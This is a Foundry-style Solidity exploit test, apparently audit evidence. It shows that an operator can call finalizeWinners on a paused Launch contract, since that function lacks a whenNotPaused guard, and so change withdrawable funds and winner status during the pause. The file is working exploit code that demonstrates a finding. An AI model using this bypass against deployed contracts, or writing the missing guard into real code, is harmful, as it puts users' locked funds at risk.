// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L08b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        // Normal protocol setup: active group that does NOT finalize at participation
        _setupLaunchGroup();

        _victim(user1);
        _attacker(operator);
        _protocol(address(launch));

        // Victim participates normally: 1000 tokens => 1000 currency locked in the contract
        _victimParticipate();

        uint256 withdrawableBefore = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawableBefore, 0, "no withdrawable funds before finalization");

        // Admin pauses the contract: the protocol is supposed to be frozen
        vm.prank(admin.addr);
        launch.pause();

        // While paused, a fresh legitimate operation (another user participating) must revert
        bool freshOk = _tryParticipateFresh();
        assertFalse(freshOk, "participate must be blocked while paused");

        // ATTACK: finalizeWinners() has no whenNotPaused guard, so the operator can still
        // finalize winners and mutate fund-relevant state while the contract is paused.
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        bytes memory data = abi.encodeWithSelector(
            Launch.finalizeWinners.selector, testLaunchGroupId, winners
        );

        vm.prank(operator);
        bool ok = _bypass("finalizeWinners while paused", address(launch), data);
        assertTrue(ok, "finalizeWinners should have succeeded while paused (missing whenNotPaused)");

        // Harmful effect: withdrawable balance and winner finalization mutated during the pause
        uint256 withdrawableAfter = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(
            withdrawableAfter,
            1000 * 10 ** launch.tokenDecimals(),
            "withdrawable funds increased while paused"
        );
        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertTrue(info.isFinalized, "participation finalized while paused");
    }

    function _victimParticipate() private {
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(request, sig);
        vm.stopPrank();
    }

    function _tryParticipateFresh() private returns (bool) {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: "freshParticipationId00000000001",
            userId: "freshUserId00000000000000000001",
            userAddress: user2,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user2);
        currency.approve(address(launch), amount);
        (bool ok,) = address(launch).call(abi.encodeWithSelector(Launch.participate.selector, request, sig));
        vm.stopPrank();
        return ok;
    }
}
